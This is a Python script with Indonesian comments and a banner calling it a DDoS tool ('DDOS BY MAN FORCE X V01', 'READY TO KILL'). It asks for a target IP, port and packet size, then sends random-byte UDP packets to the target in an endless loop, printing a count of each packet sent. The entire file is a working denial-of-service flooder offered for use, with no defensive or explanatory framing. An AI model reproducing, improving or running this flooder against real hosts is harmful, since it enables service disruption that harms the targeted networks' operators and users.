import socket
import random
import os
import sys

# Kode Warna ANSI
G = '\033[92m' # Hijau
R = '\033[91m' # Merah
Y = '\033[93m' # Kuning
W = '\033[0m'  # Putih/Reset

def banner():
    os.system("clear")
    # Banner Sangar Boss
    print(f"""{R}
  __  __          _   _   ______ ____  _____   _____  ______  __   __
 |  \/  |   /\   | \ | | |  ____/ __ \|  __ \ / ____||  ____| \ \ / /
 | \  / |  /  \  |  \| | | |__ | |  | | |__) | |     | |__     \ V / 
 | |\/| | / /\ \ | . ` | |  __|| |  | |  _  /| |     |  __|     > <  
 | |  | |/ ____ \| |\  | | |   | |__| | | \ \| |____ | |____   / . \ 
 |_|  |_/_/    \_\_| \_| |_|    \____/|_|  \_\\_____||______| /_/ \_\\
    {G}
             [ DDOS BY MAN FORCE X V01 ]
             [  STATUS: READY TO KILL  ]
    {W}""")

banner()
ip = input(f"{G}Target IP   : {W}")
port = int(input(f"{G}Target Port : {W}"))
strength = int(input(f"{G}Packet Size (Max 65500): {W}"))

client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
bytes_payload = random._urandom(strength)

print(f"\n{Y}[!] STARTING ATTACK ON {ip}...{W}\n")

sent = 0
while True:
    try:
        # Ganti warna tiap baris
        color = G if sent % 2 == 0 else R
        
        client.sendto(bytes_payload, (ip, port))
        sent += 1
        
        # Print berurutan ke bawah sesuai request
        print(f"{color}[*] Sent {sent} packets to {ip} via port {port}{W}")
        
    except KeyboardInterrupt:
        print(f"\n\n{R}[!] ATTACK PAUSED BY PACK LEADER.{W}")
        break
    except Exception as e:
        print(f"\n{R}[!] ERROR: {e}{W}")
        break
